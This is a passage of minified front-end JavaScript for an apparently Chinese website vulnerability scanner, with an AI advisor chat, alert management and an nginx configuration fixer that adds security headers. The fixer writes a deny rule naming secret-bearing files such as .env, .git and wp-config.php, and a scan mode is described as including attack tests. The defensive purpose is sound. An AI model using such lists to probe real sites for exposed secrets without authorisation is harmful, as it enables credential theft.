n=a&&a.response||a&&a.reply||a&&a.message||JSON.stringify(a),l="";if(a&&a.llm_used){let u=(a.llm_provider||"LLM").toUpperCase();l='<span class="ai-tag real">真 '+ge(u)+"</span>"}else l='<span class="ai-tag local">本地规则</span>';i.innerHTML+='<div class="ai-msg bot">  <div class="ai-msg-avatar">顾问</div>  <div class="ai-msg-body">    <div class="ai-msg-name">安全顾问 '+l+'</div>    <div class="ai-msg-content">'+ql(n)+"</div>  </div></div>",i.scrollTop=i.scrollHeight}).catch(function(a){let o=document.getElementById(s);o&&o.remove(),i.innerHTML+='<div class="ai-msg bot">  <div class="ai-msg-avatar">顾问</div>  <div class="ai-msg-body"><div class="ai-msg-content">请求失败: '+ge(a.message)+"</div></div></div>"}).finally(function(){Ii=!1,r&&(r.disabled=!1,r.textContent="发送")})}function Ul(){let e=document.getElementById("ai-status-bar");e&&fetch("/api/ai/status").then(function(t){return t.json()}).then(function(t){!t||!t.success||(t.llm_enabled&&t.api_key_configured?e.innerHTML='<span class="ai-status-dot ok"></span><span class="ai-status-text">已连接真实 LLM · '+ge(t.provider)+" / "+ge(t.model)+"</span>":e.innerHTML='<span class="ai-status-dot local"></span><span class="ai-status-text">本地规则模式（未配置 LLM Key）</span>')}).catch(function(){e.innerHTML='<span class="ai-status-dot err"></span><span class="ai-status-text">无法获取安全顾问状态</span>'})}function ql(e){if(!e)return"";let t=String(e).split(/```/),i=[];for(let r=0;r<t.length;r++)if(r%2===1)i.push('<pre class="ai-code"><code>'+ge(t[r])+"</code></pre>");else{let s=ge(t[r]);s=s.replace(/`([^`\n]+)`/g,'<code class="ai-code-inline">$1</code>'),s=s.replace(/\*\*([^*]+)\*\*/g,"<strong>$1</strong>"),s.split(/\n\n+/).forEach(function(o){let n=o.replace(/\n/g," ").trim();n&&i.push("<p>"+n+"</p>")})}return i.join("")}function Wl(){let e=document.getElementById("team-name").value.trim();if(!e){ne("请输入团队名","error");return}Te("/api/teams",{method:"POST",body:JSON.stringify({name:e})}).then(function(t){return t.json()}).then(function(t){t.id||t.team_id?(ne("团队已创建","success"),xi()):ne("创建失败: "+JSON.stringify(t),"error")}).catch(function(t){ne("创建失败: "+t.message,"error")})}function Zl(e){let t=rt.find(function(a){return a.id===e});if(!t)return;let i=prompt("修改域名:",t.domain||"");if(i===null)return;let r=prompt("修改负责人:",t.owner||"");if(r===null)return;let s=prompt("修改描述:",t.description||"");s!==null&&Te("/api/assets/"+e,{method:"PATCH",body:JSON.stringify({domain:i.trim(),owner:r.trim(),description:s.trim()})}).then(function(a){return a.json()}).then(function(a){a.id||a.success?(ne("资产更新成功","success"),rn()):ne(vt(a)||"更新失败","error")}).catch(function(a){ne("更新失败: "+a.message,"error")})}function Xl(e){confirm("确定要删除此资产吗？")&&Te("/api/assets/"+e,{method:"DELETE"}).then(function(t){if(t.ok||t.status===204)ne("资产已删除","success"),rn();else return t.json().then(function(i){throw new Error(vt(i)||"删除失败")})}).catch(function(t){ne("删除失败: "+t.message,"error")})}function Vl(e,t){if(!t)return;let i=t;/^https?:\/\//i.test(i)||(i="https://"+i),document.getElementById("scan-url").value=i,Dt("scan"),typeof window.startScanDirect=="function"&&window.startScanDirect()}function Gl(){let e=document.getElementById("ai-chat");e&&(document.getElementById("ai-fab-badge"),e.classList.contains("show")?(e.classList.remove("show"),e.style.display=""):(e.classList.add("show"),e.style.display="",Yl(),setTimeout(function(){let t=document.getElementById("ai-input");t&&t.focus()},300)))}function nt(e,t){let i=document.getElementById("ai-chat-body");if(!i)return null;let r=document.createElement("div");r.className="ai-msg "+(t||"bot");let s=Jl(e||"");r.innerHTML=s;let a=r.querySelectorAll("pre");for(let o=0;o<a.length;o++)(function(n){let l=document.createElement("div");l.className="ai-code-block";let u=document.createElement("button");u.className="ai-code-copy",u.textContent="复制",u.onclick=function(){let h=n.textContent;if(navigator.clipboard)navigator.clipboard.writeText(h).then(function(){u.textContent="已复制",setTimeout(function(){u.textContent="复制"},1500)});else{let c=document.createElement("textarea");c.value=h,document.body.appendChild(c),c.select(),document.execCommand("copy"),document.body.removeChild(c),u.textContent="已复制",setTimeout(function(){u.textContent="复制"},1500)}},n.parentNode.insertBefore(l,n),l.appendChild(u),l.appendChild(n)})(a[o]);return i.appendChild(r),i.scrollTop=i.scrollHeight,t==="bot"&&(document.getElementById("ai-chat").classList.contains("show")||Kl()),r}function Jl(e){if(!e)return"";let t=e.replace(/&/g,"&amp;").replace(/</g,"&lt;").replace(/>/g,"&gt;"),i=[];return t=t.replace(/```([\s\S]*?)```/g,function(r,s){let a=s.replace(/^\n+|\n+$/g,"").split(`
`),o="";a.length>0&&/^(nginx|apache|javascript|python|bash|sql|html|css|json|java|php|ruby|go|rust)$/i.test(a[0].trim())&&(o=a[0].trim(),a=a.slice(1));let n=a.join(`
`),l=i.length;return i.push({code:n,lang:o}),"__CODE_BLOCK_"+l+"__"}),t=t.replace(/`([^`\n]+)`/g,'<code class="ai-inline-code">$1</code>'),t=t.replace(/\*\*([^*]+)\*\*/g,"<strong>$1</strong>"),t=t.replace(/^---\s*$/gm,'<hr class="ai-divider">'),t=t.replace(/(^|\n)((?:\s*[-*]\s+[^\n]+\n?)+)/g,function(r,s,a){let n=a.trim().split(`
`).filter(function(l){return l.trim()}).map(function(l){return"<li>"+l.replace(/^\s*[-*]\s+/,"")+"</li>"}).join("");return s+'<ul class="ai-list">'+n+"</ul>"}),t=t.replace(/(^|\n)((?:\s*\d+\.\s+[^\n]+\n?)+)/g,function(r,s,a){let n=a.trim().split(`
`).filter(function(l){return l.trim()}).map(function(l){return"<li>"+l.replace(/^\s*\d+\.\s+/,"")+"</li>"}).join("");return s+'<ol class="ai-list ol">'+n+"</ol>"}),t=t.replace(/__CODE_BLOCK_(\d+)__/g,function(r,s){let a=i[parseInt(s)];return'<div class="ai-code-wrap">'+(a.lang?'<span class="ai-code-lang">'+a.lang+"</span>":"")+"<pre><code>"+a.code+"</code></pre></div>"}),t=t.replace(/\n/g,"<br>"),t}let ri=0;function Kl(){ri++;let e=document.getElementById("ai-fab-badge");e&&(e.textContent=ri>99?"99+":String(ri),e.style.display="")}function Yl(){ri=0;let e=document.getElementById("ai-fab-badge");e&&(e.style.display="none",e.textContent="0")}function Ql(){let e=document.getElementById("ai-chat-body");if(!e)return null;let t=document.createElement("div");return t.className="ai-msg bot ai-typing-wrap",t.innerHTML='<span class="ai-typing"><span></span><span></span><span></span></span>',e.appendChild(t),e.scrollTop=e.scrollHeight,t}let ei=!1;async function Rr(){if(ei)return;let e=document.getElementById("ai-input"),t=(e.value||"").trim();if(!t)return;if(ei=!0,nt(t,"user"),e.value="",!$e()){nt("请先登录后再使用安全顾问。登录后我还能根据你的扫描历史给出个性化建议。","bot"),ei=!1;return}let i=Ql();try{let r=Pr(),s={message:t};r.api_key&&(s.api_key=r.api_key,s.provider=r.provider,s.model=r.model,s.use_llm=r.use_llm!==!1);let a=await Te("/api/ai-advisor",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(s)}),o=await a.json();i&&i.parentNode&&i.remove(),a.ok?nt(o.reply||"（无回复）","bot"):a.status===429?nt("你问得太快啦，让我歇一会儿～ 1 分钟后再试试吧！","bot"):a.status===401||a.status===403?nt("登录状态好像过期了，刷新一下页面重新登录试试？","bot"):nt(`抱歉，我刚才处理出现了问题。你再说一遍刚才的问题好吗？

（错误：`+ge(vt(o))+"）","bot")}catch{i&&i.parentNode&&i.remove(),nt(`网络连接出现问题，检查一下网络连接再试试？

如果问题一直出现，可以刷新页面试试。`,"bot")}finally{ei=!1}}function ed(e){let t=document.getElementById("ai-input");t&&(t.value=e),Rr()}function sn(e){let t=e&&(e.message||e.error||e.detail)||String(e)||"未知错误";return/timeout|timed out/i.test(t)?"网络连接超时，请检查 URL 是否可访问":/dns|getaddrinfo|Name or service not known/i.test(t)?"域名解析失败，请检查域名是否正确":/403|forbidden/i.test(t)?"目标站点拒绝访问，可能需要授权或绕过 WAF":/404|not found/i.test(t)?"目标页面不存在，请检查 URL 路径":/ssl|certificate|handshake/i.test(t)?"SSL/TLS 握手失败，证书可能无效或过期":/refused|connect/i.test(t)?"连接被拒绝，目标站点可能不可达":/failed to fetch|networkerror|网络请求失败|无法连接扫描服务/i.test(t)?"无法连接本地扫描服务，请重新打开安装包，或先运行 start.bat":/authorized|授权/i.test(t)?"请先勾选「我已获得授权扫描此目标」":/rate|limit|频率/i.test(t)?"扫描频率超限，请稍后再试":t.length>60?t.substring(0,60)+"...":t}window.friendlyError=sn;Cr(function(){ct();try{ui()}catch(e){console.warn("loadAuthChallenge error:",e)}setInterval(ct,6e4);try{}catch(e){console.warn("initScanPage error:",e)}});function td(){try{let e=`server {
    listen 80;
    server_name example.com www.example.com;
    root /var/www/html;
    index index.html index.php;

    location / {
        try_files $uri $uri/ =404;
    }

    location ~ \\.php$ {
        fastcgi_pass unix:/run/php/php-fpm.sock;
        fastcgi_param SCRIPT_FILENAME $document_root$fastcgi_script_name;
        include fastcgi_params;
    }

    access_log /var/log/nginx/access.log;
    error_log /var/log/nginx/error.log;
}`,t=document.getElementById("fixer-input");t&&(t.value=e),ne("已载入示例服务器配置")}catch(e){console.error("loadSampleConfig error:",e),ne("加载示例配置失败: "+(e.message||String(e)),"error")}}function id(){try{if(!confirm("确定要清空当前配置内容吗？"))return;let e=document.getElementById("fixer-input"),t=document.getElementById("fixer-result");e&&(e.value=""),t&&(t.innerHTML=""),ne("已清空")}catch(e){console.error("clearFixer error:",e),ne("清空失败: "+(e.message||String(e)),"error")}}function nd(){Cn("fixer-analyze-btn",!0),setTimeout(function(){Cn("fixer-analyze-btn",!1)},600);let e=document.getElementById("fixer-input");if(!e)return;let t=e.value.trim();if(!t){ne("请先输入或粘贴服务器配置");return}try{let i=rd(t);Ni=i,ad(i,t)}catch(i){console.error("analyzeFixer error:",i);let r=document.getElementById("fixer-result");r&&(r.innerHTML='<div class="card"><p style="color:var(--danger)">分析失败: '+ge(i.message||String(i))+"</p></div>")}}function rd(e){let t=[];e.split(`
`),/Strict-Transport-Security/i.test(e)||t.push({name:"HSTS 未配置",severity:"high",reason:"未设置 Strict-Transport-Security 头，浏览器不会强制使用 HTTPS，可能导致降级攻击。",fix:'add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;'}),/Content-Security-Policy/i.test(e)||t.push({name:"CSP 未配置",severity:"high",reason:"未设置 Content-Security-Policy 头，网站容易受到 XSS 攻击和数据注入。",fix:`add_header Content-Security-Policy "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; img-src 'self' data:; font-src 'self'; connect-src 'self'; frame-ancestors 'none'" always;`}),/X-Frame-Options/i.test(e)||t.push({name:"X-Frame-Options 未配置",severity:"medium",reason:"未设置 X-Frame-Options 头，网站可能被嵌入到恶意页面的 iframe 中进行点击劫持攻击。",fix:'add_header X-Frame-Options "DENY" always;'}),/X-Content-Type-Options/i.test(e)||t.push({name:"X-Content-Type-Options 未配置",severity:"medium",reason:"未设置 X-Content-Type-Options 头，浏览器可能进行 MIME 类型嗅探，导致安全问题。",fix:'add_header X-Content-Type-Options "nosniff" always;'}),/Referrer-Policy/i.test(e)||t.push({name:"Referrer-Policy 未配置",severity:"low",reason:"未设置 Referrer-Policy 头，可能泄露敏感 URL 信息给第三方网站。",fix:'add_header Referrer-Policy "strict-origin-when-cross-origin" always;'}),/Permissions-Policy/i.test(e)||t.push({name:"Permissions-Policy 未配置",severity:"low",reason:"未设置 Permissions-Policy 头，浏览器可能允许不必要的权限访问（摄像头、麦克风等）。",fix:'add_header Permissions-Policy "camera=(), microphone=(), geolocation=(), payment=()" always;'});let i=/listen\s+443/i.test(e),r=/return\s+301\s+https/i.test(e)||/rewrite.*https/i.test(e);!i&&!r&&/listen\s+80/i.test(e)&&t.push({name:"HTTP 到 HTTPS 跳转未配置",severity:"high",reason:"仅监听 HTTP 80 端口且未配置 HTTPS 跳转，所有通信为明文传输。",fix:`server {
    listen 80;
    server_name _;
    return 301 https://$host$request_uri;
}`}),/\.env|deny\s+all|location.*\.(env|git|sql|zip|bak)/i.test(e)||t.push({name:"敏感文件拦截未配置",severity:"high",reason:"未配置敏感文件访问拦截规则，.env、.git、.sql 等文件可能被直接访问。",fix:`location ~ /(.env|.git|.gitignore|.*.sql|.*.zip|.*.tar.gz|.*.bak|.*.log|wp-config.php) {
    deny all;
    return 403;
}`});let s=e,a=[],o=[];if(t.forEach(function(l){l.name==="敏感文件拦截未配置"?o.push(l.fix):l.name!=="HTTP 到 HTTPS 跳转未配置"&&a.push(l.fix)}),a.length>0||o.length>0){let l=s.lastIndexOf("}");if(l>0){let u=s.substring(0,l),h=s.substring(l);a.length>0&&a.forEach(function(c){u+="    "+c+`
`}),o.length>0&&o.forEach(function(c){c.split(`
`).forEach(function(v){v.trim()&&(u+="    "+v.trim()+`
`)})}),s=u+h}}let n=sd(e,s);return{issues:t,fixed:s,diff:n}}function sd(e,t){let i=e.split(`
`),r=t.split(`
`),s=[],a=!1;for(let o=0;o<r.length;o++)o<i.length?i[o]!==r[o]?(a||(s.push({type:"context",text:"..."}),a=!0),s.push({type:"add",text:"+ "+r[o]})):(a&&o>0&&(s.push({type:"context",text:"..."}),a=!1),s.push({type:"context",text:"  "+r[o]})):s.push({type:"add",text:"+ "+r[o]});return s}function ad(e,t){try{e=e||{issues:[],fixed:"",diff:[]},e.issues=e.issues||[],e.diff=e.diff||[];let i="",r=0,s=0,a=0;e.issues.forEach(function(n){n.severity==="high"?r++:n.severity==="medium"?s++:a++}),i+='<div class="card fade-in-up">',i+='<div class="card-title">检测结果</div>',i+='<div class="risk-stats" style="margin-bottom:0">',i+='<div class="risk-stat high"><div class="num">'+r+'</div><div class="label">高严重</div></div>',i+='<div class="risk-stat medium"><div class="num">'+s+'</div><div class="label">中严重</div></div>',i+='<div class="risk-stat low"><div class="num">'+a+'</div><div class="label">低严重</div></div>',i+="</div></div>",i+='<div class="card fade-in-up" style="animation-delay:0.1s">',i+='<div class="card-title">修复点清单</div>',e.issues.forEach(function(n){i+='<div class="issue-item">',i+='<span class="issue-severity '+n.severity+'">'+(n.severity==="high"?"高":n.severity==="medium"?"中":"低")+"</span>",i+="<div>",i+="<strong>"+ge(n.name)+"</strong>",i+='<p class="issue-reason">'+ge(n.reason)+"</p>",i+="</div></div>"}),i+="</div>",i+='<div class="card fade-in-up" style="animation-delay:0.2s">',i+='<div class="card-title">修复前后对比</div>',i+='<div class="compare-grid">',i+='<div class="compare-col"><h4><span class="dot red"></span>修复前</h4>',i+='<textarea class="compare-textarea" readonly>'+ge(t)+"</textarea></div>",i+='<div class="compare-col"><h4><span class="dot green"></span>修复后 <button class="copy-btn-sm" onclick="copyFixedConfig(this)" data-state="idle" aria-label="复制修复后配置">复制</button></h4>',i+='<textarea class="compare-textarea fixed-textarea" readonly>'+ge(e.fixed)+"</textarea></div>",i+="</div></div>",i+='<div class="card fade-in-up" style="animation-delay:0.3s">',i+='<div class="card-title">Diff 展示</div>',i+='<div class="diff-container">',e.diff.forEach(function(n){i+='<div class="diff-line '+n.type+'">'+ge(n.text)+"</div>"}),i+="</div></div>",i+='<div class="card fade-in-up" style="animation-delay:0.4s">',i+='<div class="card-title">操作</div>',i+='<div class="fixer-btns">',i+='<button class="fixer-btn success" onclick="copyFixerResult()">复制修复后配置</button>',i+='<button class="fixer-btn primary" onclick="downloadNginxConf()">下载服务器配置文件</button>',i+='<button class="fixer-btn success" onclick="downloadRepairReport()">下载修复报告包</button>',i+="</div></div>";let o=document.getElementById("fixer-result");o&&(o.innerHTML=i)}catch(i){console.error("renderFixerResult error:",i);let r=document.getElementById("fixer-result");r&&(r.innerHTML='<div class="card"><p style="color:var(--danger)">渲染失败: '+ge(i.message||String(i))+"</p></div>")}}function od(){let e=document.querySelector("#fixer-result .compare-col:last-child textarea");if(!e)return;let t=e.value,i=new Blob([t],{type:"text/plain;charset=utf-8"}),r=URL.createObjectURL(i),s=document.createElement("a");s.href=r,s.download="Nginx 配置文件",document.body.appendChild(s),s.click(),document.body.removeChild(s),URL.revokeObjectURL(r),ne("服务器配置文件已下载")}function ld(){if(!Ni){ne("请先分析配置");return}let e=Ni,t=`=== 漏洞哨兵修复报告 ===
`;t+="生成时间："+new Date().toLocaleString("zh-CN")+`

`,t+=`--- 原始风险 ---
`,e.issues.forEach(function(a,o){t+=o+1+". ["+a.severity.toUpperCase()+"] "+a.name+`
`,t+="   原因："+a.reason+`
`}),t+=`
--- 修复项 ---
`,e.issues.forEach(function(a,o){t+=o+1+". "+a.name+`：已修复
`}),t+=`
--- 修复后配置 ---
`,t+=e.fixed+`
`,t+=`
--- 复测建议 ---
`,t+=`1. 使用 curl -I 检查响应头是否包含安全头
`,t+=`2. 访问 /.env 等敏感路径应返回 403
`,t+=`3. 使用 SSL Labs 检测 HTTPS 配置
`,t+=`4. 检查 Content-Security-Policy 是否生效
`;let i=new Blob([t],{type:"text/plain;charset=utf-8"}),r=URL.createObjectURL(i),s=document.createElement("a");s.href=r,s.download="repair-report.txt",document.body.appendChild(s),s.click(),document.body.removeChild(s),URL.revokeObjectURL(r),ne("修复报告已下载")}function dd(e,t){if(t)try{let i=decodeURIComponent(atob(t));cd(i),ne("已复制到剪贴板")}catch{ne("复制失败")}}function cd(e){if(navigator.clipboard&&navigator.clipboard.writeText)navigator.clipboard.writeText(e);else{let t=document.createElement("textarea");t.value=e,t.style.position="fixed",t.style.left="-9999px",document.body.appendChild(t),t.select(),document.execCommand("copy"),document.body.removeChild(t)}}function pd(e){document.querySelectorAll(".profile-tab").forEach(function(i){i.style.display="none"});let t=document.getElementById("profile-tab-"+e);t&&(t.style.display="block",t.scrollIntoView({behavior:"smooth",block:"start"})),e==="history"&&renderScanHistory(),e==="monitor"&&renderMonitorTargets(),e==="ai-config"&&Fr(),e==="alerts"&&an(),e==="notifications"&&bd(),e==="credits"&&Zi()}function ud(e,t){let i=document.getElementById("setting-"+t);if(!i)return;let r=i.dataset.enabled==="true";i.dataset.enabled=r?"false":"true",i.classList.toggle("on",!r);let s=!r;t==="darkMode"&&(s?(document.documentElement.setAttribute("data-theme","dark"),(function(){try{localStorage.setItem("vs_dark","1")}catch{}})()):(document.documentElement.removeAttribute("data-theme"),(function(){try{localStorage.removeItem("vs_dark")}catch{}})()),updateThemeIcon(s)),t==="auto保存"&&(function(){try{localStorage.setItem("vs_autosave",s?"1":"0")}catch{}})(),t==="notify"&&(function(){try{localStorage.setItem("vs_notify",s?"1":"0")}catch{}})(),ne("设置已更新")}function Pr(){try{let e=localStorage.getItem("vs_ai_config");if(e)return JSON.parse(e)}catch{}return{api_key:"",provider:"openai",model:"",use_llm:!0}}function fd(){let e=document.getElementById("ai-config-apikey").value.trim(),t=document.getElementById("ai-config-provider").value,i=document.getElementById("ai-config-model").value.trim(),r=document.getElementById("setting-useLLM").dataset.enabled==="true",s={api_key:e,provider:t,model:i,use_llm:r};try{localStorage.setItem("vs_ai_config",JSON.stringify(s)),ne("安全顾问配置已保存")}catch(a){ne("保存失败："+(a.message||"浏览器存储受限"),"error")}}function gd(){try{localStorage.removeItem("vs_ai_config"),document.getElementById("ai-config-apikey").value="",document.getElementById("ai-config-provider").value="openai",document.getElementById("ai-config-model").value="";let e=document.getElementById("setting-useLLM");e&&(e.dataset.enabled="true",e.textContent="已开启",e.style.color="var(--success)"),ne("安全顾问配置已清除")}catch{}}function vd(e){let t=document.getElementById("setting-"+(e==="useLLM"?"useLLM":e));if(!t)return;let i=t.dataset.enabled==="true";t.dataset.enabled=i?"false":"true",t.classList.toggle("on",!i)}function an(e){let t=document.getElementById("alerts-list");t&&(t.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">正在读取告警...</div>',fetch("/api/alerts?limit=20&unread_only=false",{headers:dt()}).then(function(i){return i.json()}).then(function(i){let r=i.alerts||[];if(r.length===0){t.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">暂无告警记录</div>',document.getElementById("alerts-pagination").style.display="none";return}let s="";r.forEach(function(a){let o=!!a.is_read,n="";a.alert_type==="high_risk_found"||a.alert_type==="monitor_down"?n='<span style="background:var(--danger);color:#fff;font-size:11px;padding:2px 6px;border-radius:2px;margin-left:6px">高危</span>':a.alert_type==="score_drop"?n='<span style="background:var(--warning);color:#fff;font-size:11px;padding:2px 6px;border-radius:2px;margin-left:6px">评分下降</span>':a.alert_type==="scan_complete"&&(n='<span style="background:var(--success);color:#fff;font-size:11px;padding:2px 6px;border-radius:2px;margin-left:6px">完成</span>'),s+='<div class="menu-item" style="margin-bottom:8px;opacity:'+(o?"0.7":"1")+'">',s+='<div style="flex:1">',s+='<div style="font-weight:600;font-size:14px">'+ge(a.title||a.message||"告警")+n+"</div>",s+='<div style="font-size:12px;color:var(--text-secondary);margin-top:4px">'+ge(a.created_at||"")+"</div>",s+='<div style="font-size:13px;color:var(--text);margin-top:4px">'+ge(a.message||"")+"</div>",s+="</div>",o||(s+='<button class="fixer-btn secondary" style="height:32px;padding:0 12px;font-size:12px;margin-left:8px;white-space:nowrap" onclick="markAlertRead('+a.id+', event)">标记已读</button>'),s+="</div>"}),t.innerHTML=s,document.getElementById("alerts-pagination").style.display="none",ct()}).catch(function(i){t.innerHTML='<div style="text-align:center;padding:20px;color:var(--text-secondary)">读取失败</div>'}))}function hd(e,t){t&&t.stopPropagation(),fetch("/api/alerts/"+e+"/read",{method:"POST",headers:dt()}).then(function(i){return i.json()}).then(function(i){i.success&&(an(),ct())})}function md(){fetch("/api/alerts?limit=100",{headers:dt()}).then(function(e){return e.json()}).then(function(e){let i=(e.alerts||[]).filter(function(s){return!s.is_read});if(i.length===0){ne("没有未读告警");return}let r=0;i.forEach(function(s){fetch("/api/alerts/"+s.id+"/read",{method:"POST",headers:dt()}).then(function(){r++,r>=i.length&&(an(),ct(),ne("已全部标记为已读"))})})})}function ct(){if(!$e()){let e=document.getElementById("nav-alert-badge");e&&(e.style.display="none");return}fetch("/api/alerts/unread-count",{headers:dt()}).then(function(e){return e.json()}).then(function(e){let t=document.getElementById("nav-alert-badge");if(!t)return;let i=e.unread_count||0;i>0?(t.textContent=i>99?"99+":i,t.style.display="inline-block"):t.style.display="none"})}function bd(){fetch("/api/me/notifications",{headers:dt()}).then(function(e){return e.json()}).then(function(e){if(e.success){let t=document.getElementById("notify-email-input"),i=document.getElementById("notify-webhook-input"),r=document.getElementById("notify-threshold-select");t&&(t.value=e.email||""),i&&(i.value=e.webhook||""),r&&(r.value=e.threshold||"high")}})}function yd(){let e=document.getElementById("notify-email-input").value.trim(),t=document.getElementById("notify-webhook-input").value.trim(),i=document.getElementById("notify-threshold-select").value;fetch("/api/me/notifications",{method:"POST",headers:Object.assign({"Content-Type":"application/json"},dt()),body:JSON.stringify({email:e,webhook:t,threshold:i})}).then(function(r){return r.json()}).then(function(r){r.success?ne("通知设置已保存","success"):ne(r.error||"保存失败","error")})}function xd(){let e=document.getElementById("ai-config-apikey"),t=document.getElementById("ai-config-eye");!e||!t||(e.type==="password"?(e.type="text",t.textContent="隐藏"):(e.type="password",t.textContent="显示"))}function Fr(){let e=Pr(),t=document.getElementById("ai-config-apikey"),i=document.getElementById("ai-config-provider"),r=document.getElementById("ai-config-model"),s=document.getElementById("setting-useLLM");if(t&&(t.value=e.api_key||""),i&&(i.value=e.provider||"openai"),r&&(r.value=e.model||""),s){let a=e.use_llm!==!1;s.dataset.enabled=a?"true":"false",s.classList.toggle("on",a)}}let st=null;function jr(){try{if(window.__TAURI__||window.__TAURI_INTERNALS__)return}catch{}if(window.matchMedia&&window.matchMedia("(display-mode: standalone)").matches||document.getElementById("pwa-install-banner"))return;let e=document.createElement("div");e.id="pwa-install-banner",e.style.cssText="position:fixed;left:16px;right:16px;bottom:16px;z-index:9998;background:#1e293b;color:#fff;border:1px solid rgba(115,201,144,0.35);border-radius:12px;padding:12px 14px;box-shadow:0 14px 32px rgba(0,0,0,0.28);display:flex;gap:12px;align-items:center;justify-content:space-between;flex-wrap:wrap",e.innerHTML='<div style="min-width:220px;flex:1"><div style="font-size:13px;font-weight:700;margin-bottom:2px">安装为桌面应用</div><div style="font-size:12px;color:#cbd5e1;line-height:1.5">把漏洞哨兵加入桌面或开始菜单，像 App 一样直接打开。</div></div><div style="display:flex;gap:8px;flex-wrap:wrap"><button id="pwa-install-btn" style="background:#73c990;color:#0f172a;border:none;padding:8px 14px;border-radius:8px;font-weight:700;cursor:pointer">立即安装</button><button id="pwa-install-close" style="background:transparent;color:#cbd5e1;border:1px solid rgba(203,213,225,0.28);padding:8px 14px;border-radius:8px;cursor:pointer">稍后</button></div>',document.body.appendChild(e);var t=document.getElementById("pwa-install-close"),i=document.getElementById("pwa-install-btn");t&&t.addEventListener("click",function(){e.remove();try{localStorage.setItem("vs_pwa_banner_hidden","true")}catch{}}),i&&i.addEventListener("click",async function(){st?(st.prompt(),await st.userChoice,st=null):ne("当前不支持浏览器安装提示。","info"),e.remove();try{localStorage.setItem("vs_pwa_banner_hidden","true")}catch{}})}window.addEventListener("beforeinstallprompt",function(e){e.preventDefault(),st=e;try{if(localStorage.getItem("vs_pwa_banner_hidden")==="true")return}catch{}jr()});window.addEventListener("appinstalled",function(){st=null;const e=document.getElementById("pwa-install-banner");e&&e.remove()});Cr(function(){let e=Ce("app");if(e&&dn){e.innerHTML=dn;try{Di(localStorage.getItem("vs_locale")||"zh-CN")}catch{Di("zh-CN")}}try{Bl()}catch(c){console.warn("initAuthCheckboxBinding error:",c)}try{st&&localStorage.getItem("vs_pwa_banner_hidden")!=="true"&&jr()}catch{}Gr().then(function(c){let p=c&&c.data||c||{};p.stripe_publishable_key&&(window.__STRIPE_PUBLISHABLE_KEY__=p.stripe_publishable_key),p.public_base_url&&(window.__PUBLIC_BASE_URL__=p.public_base_url)}).catch(function(){});let t=Ce("skeleton-screen");t&&t.classList.add("hidden"),setTimeout(function(){t&&(t.style.display="none")},350);try{Ir()}catch{}let i={quick:"约 1-2 秒 · 仅响应头",standard:"约 3-5 秒 · 推荐",deep:"约 10+ 秒 · 含攻击测试"};document.querySelectorAll(".scan-depth-opt").forEach(function(c){c.addEventListener("click",function(p){p.preventDefault();let v=this.getAttribute("data-value"),m=this.querySelector('input[type="radio"]');m&&(m.checked=!0,m.dispatchEvent(new Event("change",{bubbles:!0}))),document.querySelectorAll(".scan-depth-opt").forEach(function(y){y.classList.remove("active"),y.style.background="var(--bg)",y.style.color="var(--text)"}),this.classList.add("active"),this.style.background="var(--primary)",this.style.color="#fff";let f=document.getElementById("depth-hint");f&&(f.textContent=i[v]||"约 3-5 秒 · 推荐")})});try{updateProfileStats()}catch(c){console.warn("updateProfileStats error:",c)}try{St()}catch(c){console.warn("updateAuthUI error:",c)}try{typeof window.loadDashboard=="function"&&window.loadDashboard()}catch(c){console.warn("loadDashboard error:",c)}try{Fr()}catch(c){console.warn("renderAIConfig error:",c)}try{let c=document.getElementById("setting-notify");if(c){let p=localStorage.getItem("vs_notify")!=="0";c.dataset.enabled=p?"true":"false",c.classList.toggle("on",p)}}catch{}$e()&&typeof window.loadTrendChart=="function"&&window.loadTrendChart(30),$e()&&Te("/api/history?limit=1").then(function(c){c.status===401&&typeof ne=="function"&&ne("登录已过期，请重新登录")}).catch(function(){});try{if(localStorage.getItem("vs_dark")==="1"){document.documentElement.setAttribute("data-theme","dark");let c=Ce("setting-darkMode");c&&(c.dataset.enabled="true",c.textContent="已开启",c.style.color="var(--success)"),s(!0)}}catch{}function r(){let c=document.documentElement.getAttribute("data-theme")==="dark";if(c){document.documentElement.removeAttribute("data-theme");try{localStorage.removeItem("vs_dark")}catch{}let p=Ce("setting-darkMode");p&&(p.dataset.enabled="false",p.textContent="未开启",p.style.color="var(--text-lighter)"),ne("已切换至亮色模式")}else{document.documentElement.setAttribute("data-theme","dark");try{localStorage.setItem("vs_dark","1")}catch{}let p=Ce("setting-darkMode");p&&(p.dataset.enabled="true",p.textContent="已开启",p.style.color="var(--success)"),ne("已切换至暗色模式")}s(!c)}window.toggleThemeQuick=r;function s(c){let p=Ce("theme-icon");p&&(c?p.innerHTML='<path d="M21 12.79A9 9 0 1 1 11.21 3 7 7 0 0 0 21 12.79z"/>':p.innerHTML='<circle cx="12" cy="12" r="5"/><path d="M12 1v2M12 21v2M4.22 4.22l1.42 1.42M18.36 18.36l1.42 1.42M1 12h2M21 12h2M4.22 19.78l1.42-1.42M18.36 5.64l1.42-1.42"/>')}window.updateThemeIcon=s;let a=Ce("login-password");a&&a.addEventListener("keydown",function(c){c.key==="Enter"&&zn()});let o=Ce("reg-email"),n=Ce("reg-password"),l=Ce("reg-password2");o&&o.addEventListener("keydown",function(c){c.key==="Enter"&&Jt()}),n&&n.addEventListener("keydown",function(c){c.key==="Enter"&&Jt()}),l&&l.addEventListener("keydown",function(c){c.key==="Enter"&&Jt()});let u=Ce("scan-url");u&&u.addEventListener("keydown",function(c){if(c.key!=="Enter")return;let p=document.getElementById("auth-check-step1");p&&p.checked&&$e()?typeof window.startScanDirect=="function"&&window.startScanDirect():typeof window.goVerifyStep2=="function"&&window.goVerifyStep2()}),document.addEventListener("keydown",function(c){if(c.key==="Escape"){let p=document.getElementById("ai-chat");if(p&&p.classList.contains("show")){p.classList.remove("show"),p.style.display="";return}document.querySelectorAll('.modal.show, [id$="-modal"][style*="display: block"]').forEach(function(m){m.style.display="none",m.classList.remove("show")})}if((c.ctrlKey||c.metaKey)&&c.key==="k"){c.preventDefault();let p=document.getElementById("scanUrl")||document.getElementById("scan-url");p&&(p.focus(),p.select())}if((c.ctrlKey||c.metaKey)&&c.key==="/"){c.preventDefault();let p=document.querySelector('[onclick*="aiChat" i], [onclick*="openAiAdvisor" i], [onclick*="showAiChat" i], #ai-advisor-btn, 